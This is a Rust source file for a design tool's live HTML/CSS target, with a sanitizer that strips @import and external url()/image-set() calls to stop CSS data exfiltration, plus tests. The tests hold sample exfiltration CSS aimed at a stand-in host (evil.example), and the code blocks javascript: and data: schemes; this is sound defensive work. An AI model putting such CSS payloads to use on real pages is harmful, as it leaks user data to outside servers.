//! `LiveTarget` implementation for `target html` (CSS/React).
//!
//! Enforces the **byte-identity Tier 1 invariant**: `structural_fingerprint` is the exact
//! 128-bit hash of the generated `.pc.tsx` module bytes, so `PatchTier::StyleOnly` is
//! emitted if and only if the rendered React module is byte-identical to the prior revision.

use std::collections::BTreeMap;
use std::path::Path;

use paperclip::{validate_graph, PcGraph, TargetSchemaRegistry};
use paperclip::live::{content_hash_hex, LiveTarget, LiveTargetOutput};

use crate::css::{emit_react_tsx, lower_html_css};
use crate::schema::html_target_schema;

/// Decode CSS backslash escape sequences (e.g. `\75 rl` → `url`, `\68 ttps` → `https`, `\@` → `@`)
/// so obfuscated `@import`, `url(...)`, and `image-set(...)` payloads cannot bypass sanitization.
fn decode_css_escapes(css: &str) -> String {
    let chars: Vec<char> = css.chars().collect();
    let mut out = String::with_capacity(css.len());
    let mut i = 0;
    while i < chars.len() {
        if chars[i] == '\\' && i + 1 < chars.len() {
            if chars[i + 1].is_ascii_hexdigit() {
                let start = i + 1;
                let mut end = start;
                while end < chars.len() && end - start < 6 && chars[end].is_ascii_hexdigit() {
                    end += 1;
                }
                let hex: String = chars[start..end].iter().collect();
                if let Ok(code) = u32::from_str_radix(&hex, 16) {
                    if let Some(decoded) = char::from_u32(code).filter(|c| *c != '\0') {
                        out.push(decoded);
                        i = end;
                        // CSS syntax consumes one optional trailing whitespace after a hex escape.
                        if i < chars.len()
                            && matches!(chars[i], ' ' | '\t' | '\n' | '\r' | '\u{000C}')
                        {
                            i += 1;
                        }
                        continue;
                    }
                }
            } else if chars[i + 1] != '\n' && chars[i + 1] != '\r' {
                out.push(chars[i + 1]);
                i += 2;
                continue;
            }
        }
        out.push(chars[i]);
        i += 1;
    }
    out
}

fn is_unsafe_css_url(raw: &str) -> bool {
    let inner = raw
        .trim()
        .trim_matches(|c| c == '"' || c == '\'')
        .trim();
    let lower: String = inner
        .chars()
        .filter(|c| !c.is_ascii_control())
        .collect::<String>()
        .to_ascii_lowercase();
    lower.starts_with("http://")
        || lower.starts_with("https://")
        || lower.starts_with("//")
        || lower.starts_with("ftp:")
        || lower.starts_with("javascript:")
        || lower.starts_with("vbscript:")
        || lower.starts_with("data:text/html")
        || lower.starts_with("data:image/svg")
}

/// Strip CSS `/* ... */` comments outside quoted string literals so obfuscated payloads like
/// `url(/*x*/"https://evil.example")` or `image-set(/*x*/"https://...")` cannot slip past
/// URL inspection.
fn strip_css_comments(css: &str) -> String {
    let bytes = css.as_bytes();
    let mut out = String::with_capacity(css.len());
    let mut i = 0;
    let mut quote: Option<u8> = None;
    while i < bytes.len() {
        let b = bytes[i];
        if let Some(q) = quote {
            if b == b'\\' && i + 1 < bytes.len() {
                let ch = css[i..].chars().next().unwrap();
                out.push(ch);
                i += ch.len_utf8();
                if i < bytes.len() {
                    let next = css[i..].chars().next().unwrap();
                    out.push(next);
                    i += next.len_utf8();
                }
                continue;
            }
            if b == q {
                quote = None;
            }
            let ch = css[i..].chars().next().unwrap();
            out.push(ch);
            i += ch.len_utf8();
            continue;
        }
        if b == b'"' || b == b'\'' {
            quote = Some(b);
            out.push(b as char);
            i += 1;
            continue;
        }
        if b == b'/' && bytes.get(i + 1) == Some(&b'*') {
            i += 2;
            while i + 1 < bytes.len() && !(bytes[i] == b'*' && bytes[i + 1] == b'/') {
                i += 1;
            }
            i = (i + 2).min(bytes.len());
            continue;
        }
        let ch = css[i..].chars().next().unwrap();
        out.push(ch);
        i += ch.len_utf8();
    }
    out
}

/// Inspect the argument body of `image-set(...)` / `-webkit-image-set(...)` for any unsafe
/// URL inside quoted strings or nested `url(...)` calls (case-insensitive, comma-safe for
/// `data:image/png;base64,...`).
fn image_set_has_unsafe_url(inner: &str) -> bool {
    let bytes = inner.as_bytes();
    let mut i = 0;
    while i < bytes.len() {
        let b = bytes[i];
        if b == b'"' || b == b'\'' {
            let q = b;
            let start = i + 1;
            i = start;
            while i < bytes.len() {
                if bytes[i] == b'\\' && i + 1 < bytes.len() {
                    i += 2;
                    continue;
                }
                if bytes[i] == q {
                    break;
                }
                i += 1;
            }
            let literal = &inner[start..i.min(bytes.len())];
            if is_unsafe_css_url(literal) {
                return true;
            }
            i = (i + 1).min(bytes.len());
            continue;
        }
        if bytes
            .get(i..i + 4)
            .is_some_and(|s| s.eq_ignore_ascii_case(b"url("))
        {
            if let Some(rel_end) = inner[i + 4..].find(')') {
                let arg = &inner[i + 4..i + 4 + rel_end];
                if is_unsafe_css_url(arg) {
                    return true;
                }
                i += 4 + rel_end + 1;
                continue;
            }
            return true;
        }
        let ch = inner[i..].chars().next().unwrap();
        i += ch.len_utf8();
    }
    false
}

/// Sanitize live-injected CSS against outbound network exfiltration (e.g. external `url(...)`,
/// `image-set(...)` paired with attribute selectors on logged-in screens, CSS backslash escapes,
/// comment obfuscation, or `@import` directives).
pub fn sanitize_live_css(css: &str) -> String {
    let decoded = strip_css_comments(&decode_css_escapes(css));

    // 1. Strip all `@import ...;` directives (whether at line start or mid-line), UTF-8 safely.
    let mut no_imports = String::with_capacity(decoded.len());
    let raw_bytes = decoded.as_bytes();
    let mut k = 0;
    while k < raw_bytes.len() {
        if raw_bytes
            .get(k..k + 7)
            .is_some_and(|s| s.eq_ignore_ascii_case(b"@import"))
        {
            let prev_is_ident =
                k > 0 && (raw_bytes[k - 1].is_ascii_alphanumeric() || raw_bytes[k - 1] == b'-');
            let next_is_ident = raw_bytes
                .get(k + 7)
                .is_some_and(|b| b.is_ascii_alphanumeric() || *b == b'-');
            if !prev_is_ident && !next_is_ident {
                k += 7;
                while k < raw_bytes.len() && raw_bytes[k] != b';' && raw_bytes[k] != b'\n' {
                    k += 1;
                }
                if k < raw_bytes.len() {
                    k += 1;
                }
                continue;
            }
        }
        let ch = decoded[k..].chars().next().unwrap();
        no_imports.push(ch);
        k += ch.len_utf8();
    }

    // 2. Neutralize external `url(...)` and `image-set(...)` / `-webkit-image-set(...)` calls.
    let bytes = no_imports.as_bytes();
    let mut out = String::with_capacity(no_imports.len());
    let mut i = 0;
    while i < bytes.len() {
        // Check `image-set(` or `-webkit-image-set(`
        let image_set_len = if bytes
            .get(i..i + 18)
            .is_some_and(|s| s.eq_ignore_ascii_case(b"-webkit-image-set("))
        {
            Some(18)
        } else if bytes
            .get(i..i + 10)
            .is_some_and(|s| s.eq_ignore_ascii_case(b"image-set("))
        {
            Some(10)
        } else {
            None
        };
        if let Some(prefix_len) = image_set_len {
            // Find matching closing paren (nested `url(...)` may appear inside `image-set(...)`).
            let mut depth = 1usize;
            let mut j = i + prefix_len;
            while j < bytes.len() && depth > 0 {
                match bytes[j] {
                    b'(' => depth += 1,
                    b')' => depth -= 1,
                    _ => {}
                }
                j += 1;
            }
            let inner = &no_imports[i + prefix_len..j.saturating_sub(1)];
            if image_set_has_unsafe_url(inner) {
                out.push_str("none");
            } else {
                out.push_str(&no_imports[i..j]);
            }
            i = j;
            continue;
        }

        if bytes
            .get(i..i + 4)
            .is_some_and(|s| s.eq_ignore_ascii_case(b"url("))
        {
            if let Some(rel_end) = no_imports[i + 4..].find(')') {
                let inner = &no_imports[i + 4..i + 4 + rel_end];
                if is_unsafe_css_url(inner) {
                    out.push_str("none");
                } else {
                    out.push_str(&no_imports[i..=i + 4 + rel_end]);
                }
                i += 4 + rel_end + 1;
                continue;
            }
        }
        let ch = no_imports[i..].chars().next().unwrap();
        out.push(ch);
        i += ch.len_utf8();
    }
    out
}

/// First-party `target html` implementation of [`LiveTarget`].
#[derive(Debug, Clone, Default)]
pub struct HtmlLiveTarget {
    /// When true (live WebSocket / dev overlay mode), strips external `url(...)` and `@import`
    /// from `style_payload` to prevent CSS data exfiltration.
    pub sanitize_css: bool,
}

impl HtmlLiveTarget {
    pub fn live_safe() -> Self {
        Self { sanitize_css: true }
    }
}

impl LiveTarget for HtmlLiveTarget {
    fn target_id(&self) -> &str {
        "html"
    }

    fn compile_entry(&self, graph: &PcGraph, entry: &str) -> Result<LiveTargetOutput, String> {
        let lowered = lower_html_css(graph)?;
        let file_name = Path::new(entry)
            .file_name()
            .and_then(|s| s.to_str())
            .unwrap_or("component.pc");
        let css_import = format!("./{file_name}.css");
        let tsx = emit_react_tsx(&lowered, &css_import);

        let style_payload = if self.sanitize_css {
            sanitize_live_css(&lowered.css)
        } else {
            lowered.css.clone()
        };

        let structural_fingerprint = content_hash_hex(tsx.as_bytes());
        let style_hash = content_hash_hex(style_payload.as_bytes());

        let mut registry = TargetSchemaRegistry::default();
        registry.register(html_target_schema());
        let diagnostics = validate_graph(graph, &registry);

        let mut artifacts = BTreeMap::new();
        artifacts.insert(".tsx".to_string(), tsx);
        artifacts.insert(".css".to_string(), lowered.css);

        Ok(LiveTargetOutput {
            structural_fingerprint,
            style_hash,
            style_payload,
            artifacts,
            diagnostics,
        })
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use paperclip::MemoryFileLoader;
    use paperclip::live::{LiveSession, PatchTier};

    #[test]
    fn sanitize_live_css_strips_external_urls_and_imports_while_preserving_valid_css() {
        let raw = r#"@import url("https://evil.example/a.css");
:root { --surface: #121216; }
.card {
  background: url("https://evil.example/leak?x=a"), linear-gradient(135deg, var(--surface), #000);
  mask-image: url(//evil.example/m.svg);
  list-style-image: url('data:image/svg+xml,<svg/>');
  cursor: url("./local.png"), pointer;
}"#;
        let clean = sanitize_live_css(raw);
        assert!(!clean.contains("@import"), "{clean}");
        assert!(!clean.contains("evil.example"), "{clean}");
        assert!(!clean.contains("data:image/svg"), "{clean}");
        assert!(clean.contains("background: none, linear-gradient(135deg, var(--surface), #000);"), "{clean}");
        assert!(clean.contains("cursor: url(\"./local.png\"), pointer;"), "{clean}");
    }

    #[test]
    fn differential_soundness_tier1_never_emits_when_tsx_bytes_differ() {
        let tokens_v1 = r#"
target any
public variant light
public token {
  surface: #121216
  ink: #f3f2ed
  space05: 16px
}
token variant light {
  surface: #ffffff
  ink: #111216
}
"#;
        let card_v1 = r#"
target html
import "./tokens.pc" as theme
public component Card {
  variant active
  render div root {
    style {
      background: theme.surface
      color: theme.ink
      padding: theme.space05
    }
    style variant active {
      borderColor: #6095ff
    }
    span title {
      text "Hello"
    }
  }
}
"#;

        let loader = MemoryFileLoader::default()
            .with_file("tokens.pc", tokens_v1)
            .with_file("card.pc", card_v1);

        let mut session = LiveSession::new(HtmlLiveTarget::live_safe());
        let init_tok = session.register_entry("tokens.pc", &loader);
        let init_card = session.register_entry("card.pc", &loader);
        let mut last_tsx = init_card.artifacts.get(".tsx").unwrap().clone();
        assert!(init_tok.ok && init_card.ok);

        // Sequence of diverse edits: (file, new_source, expected_tier_for_card)
        let edits: Vec<(&str, String, PatchTier)> = vec![
            // 1. Token color edit -> StyleOnly for card.pc!
            (
                "tokens.pc",
                tokens_v1.replace("#121216", "#181820"),
                PatchTier::StyleOnly,
            ),
            // 2. Token variant light edit -> StyleOnly!
            (
                "tokens.pc",
                tokens_v1.replace("#ffffff", "#f8f9fb"),
                PatchTier::StyleOnly,
            ),
            // 3. Adding a style declaration -> StyleOnly!
            (
                "card.pc",
                card_v1.replace("padding: theme.space05", "padding: theme.space05\n      radius: 12px"),
                PatchTier::StyleOnly,
            ),
            // 4. Deleting a style declaration -> StyleOnly (whole-sheet replaceSync handles deletion!)
            (
                "card.pc",
                card_v1.replace("padding: theme.space05", ""),
                PatchTier::StyleOnly,
            ),
            // 5. Changing default text -> MUST escalate to Structural!
            (
                "card.pc",
                card_v1.replace("Hello", "Updated Title"),
                PatchTier::Structural,
            ),
            // 6. Inserting an element at top (shifts ordinal hashes!) -> MUST escalate to Structural!
            (
                "card.pc",
                card_v1.replace("span title {", "div badge { text \"New\" }\n    span title {"),
                PatchTier::Structural,
            ),
            // 7. Adding a prop -> MUST escalate to Structural!
            (
                "card.pc",
                card_v1.replace("  variant active\n", "  prop subtitle = \"Sub\"\n  variant active\n"),
                PatchTier::Structural,
            ),
        ];

        let mut mem_sources = MemoryFileLoader::default()
            .with_file("tokens.pc", tokens_v1)
            .with_file("card.pc", card_v1);

        for (idx, (file, new_src, expected_tier)) in edits.into_iter().enumerate() {
            mem_sources = mem_sources.with_file(file, new_src.clone());
            let envs = session.update_file(file, new_src, Some("test".to_string()), &loader);
            let card_env = envs
                .iter()
                .find(|e| e.file == "card.pc")
                .expect("card.pc must be affected");
            assert!(card_env.ok, "edit {idx} failed: {:?}", card_env.error);
            assert_eq!(
                card_env.tier, expected_tier,
                "edit {idx} tier mismatch: got {:?}, expected {:?}",
                card_env.tier, expected_tier
            );

            // Independently recompile .pc.tsx from scratch and verify byte-identity soundness!
            let fresh_graph = PcGraph::load("card.pc", &mem_sources).unwrap();
            let fresh_lowered = lower_html_css(&fresh_graph).unwrap();
            let fresh_tsx = emit_react_tsx(&fresh_lowered, "./card.pc.css");
            if card_env.tier == PatchTier::StyleOnly {
                assert_eq!(
                    fresh_tsx, last_tsx,
                    "SOUNDNESS VIOLATION on edit {idx}: StyleOnly emitted despite .pc.tsx change!"
                );
            } else if card_env.tier == PatchTier::Structural {
                last_tsx = fresh_tsx;
            }
        }
    }

    #[test]
    fn sanitize_live_css_handles_multibyte_utf8_and_midline_imports_without_panic() {
        let css = "/* 🚀🔥 */ .card { content: \"—é🎉\"; background: url(\"https://evil.example/track.png\"); } @import \"https://evil.example/x.css\"; .ok { background: url(\"./local.png\"); }";
        let clean = sanitize_live_css(css);
        assert!(!clean.contains("https://evil.example"));
        assert!(!clean.contains("@import"));
        assert!(clean.contains("—é🎉"));
        assert!(clean.contains("url(\"./local.png\")"));
    }
}
